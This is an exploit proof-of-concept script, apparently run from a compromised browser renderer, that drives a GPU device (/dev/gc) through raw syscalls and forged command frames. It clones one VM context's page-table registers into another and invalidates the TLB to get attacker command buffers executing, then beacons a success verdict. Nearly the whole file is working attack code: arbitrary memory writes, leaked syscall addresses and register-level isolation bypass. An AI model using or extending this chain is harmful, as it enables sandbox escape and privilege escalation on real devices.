// probe564 — vmid1 PT clone + L2/TLB invalidate, then execute the user IB.
//
// probe501 cloned vmid0's context into vmid1 (0x28ed=0x64de0005,
// 0x292d=0x0fbfffff) and submitted an IB, but never invalidated the TLB.
// The CP kept the cached empty vmid1 translation, so the fetch faulted and
// the renderer died.  This probe is probe501 plus one step: after the clone,
// write VM_L2_CNTL2 (0x2841)=3 (INVALIDATE_ALL_L1_TLBS|INVALIDATE_L2_CACHE),
// then submit.  The IB reads the scratch dword at 0xf800146000 (written to 3
// just before the invalidate) into 0x226e, so post=0x3 proves execution.
//
// R0 open | R1-R6 place IB at GPU VA 0xf800145000 (reads 0xf800146000)
// R7/R8  copy 0x64de0005 -> 0x28ed (vmid1 PT base)
// R9/R10 copy 0x0fbfffff -> 0x292d (vmid1 window end)
// R11/R12 write 3 -> 0xf800146000, copy it -> 0x2841 (invalidate)  <-- new
// R13 submit | R14 sleep 50ms | R15 READ + synchronous VERDICT
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133, SUBMIT = 0xc0108102;
const IB_LO = 0x00145000, IB_HI = 0x000000f8;
const SRC_LO = 0x00146000, SRC_HI = 0x000000f8; // IB reads this scratch
const SCR_LO = 0x00146000, SCR_HI = 0x000000f8; // clone/invalidate writes it (ends at 3)
const IB = [0xc0044000, 0x00100002, SRC_LO, SRC_HI, 0x0000226e, 0x00000000];
globalThis.POC_ROUNDS = 17;

let P = 0, F = 0, C = 0, ro = 0, ts = 0, fd = -1, submitBuf = 0, ibRec = 0;
let val = -1, subRet = -2, subErr = -9;

function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function wrframe(value, lo, hi) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0xc0001000); write32(F + 0x3c, 0);
  write32(F + 0x04, 0xc0033700); write32(F + 0x08, 0x00000200);
  write32(F + 0x0c, lo); write32(F + 0x10, hi); write32(F + 0x14, value);
  write32(F + 0x18, 0xc0001000); write32(F + 0x1c, 0);
}
function copyreg(lo, hi, dst) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000); write32(F + 0x0c, 0x00100002);
  write32(F + 0x10, lo); write32(F + 0x14, hi); write32(F + 0x18, dst);
  write32(F + 0x1c, 0);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16); ts = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  write64(ts, 0n); write64(ts + 8, 50000000n);
  submitBuf = malloc(0x10); write32(submitBuf + 0, 0); write32(submitBuf + 4, 1);
  ibRec = malloc(0x10);
  write32(ibRec + 0, 0xc0023f00); write32(ibRec + 4, IB_LO); write32(ibRec + 8, IB_HI); write32(ibRec + 12, 6);
  write64(submitBuf + 8, BigInt(ibRec));
  globalThis.PROBE_OUTPUTS = [];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function oracle() { return Number((u64(ro) >> 8n) & 0xffffffffn) >>> 0; }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, ER];
  if (R >= 1 && R <= 6) { const i = R - 1; wrframe(IB[i], IB_LO + i * 4, IB_HI); return [FR('w' + i), RD('q' + i), CL('x' + i), ER]; }
  if (R === 7) { wrframe(0x64de0005, SCR_LO, SCR_HI); return [FR('v1'), RD('q7'), CL('y1'), ER]; }
  if (R === 8) { copyreg(SCR_LO, SCR_HI, 0x28ed); return [FR('pt'), RD('q8'), CL('z1'), ER]; }
  if (R === 9) { wrframe(0x0fbfffff, SCR_LO, SCR_HI); return [FR('v2'), RD('q9'), CL('y2'), ER]; }
  if (R === 10) { copyreg(SCR_LO, SCR_HI, 0x292d); return [FR('we'), RD('q10'), CL('z2'), ER]; }
  if (R === 11) { wrframe(3, SCR_LO, SCR_HI); return [FR('v3'), RD('q11'), CL('y3'), ER]; }
  if (R === 12) { copyreg(SCR_LO, SCR_HI, 0x2841); return [FR('inv'), RD('q12'), CL('z3'), ER]; }
  if (R === 13) return [{ rax: 54, address: t.syscall_wrapper, args: [fd, SUBMIT, submitBuf], tag: 'sub' }, ER];
  if (R === 14) return [{ rax: 240, address: t.syscall_wrapper, args: [ts, 0], tag: 'sleep' }, ER];
  if (R === 15) return [RD('rp'), ER];
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { fd = n(v[1]); return false; }
  if (R === 13) {
    subRet = n(v[1]);
    try { const ep = BigInt.asIntN(64, v[2]); if (ep > 0n) subErr = read_uint32(read_memory(Number(ep), 4, 'P564E'), 0); } catch (e) {}
    return false;
  }
  if (R === 15) {
    val = oracle() >>> 0;
    beacon('VERDICT', `P564|post=0x${val.toString(16)}|sub=${subRet}/e${subErr}|exec=${val === 3 ? 1 : 0}`);
    flush_beacons();
    return true;
  }
  return false;
}
function poc_finish() {}
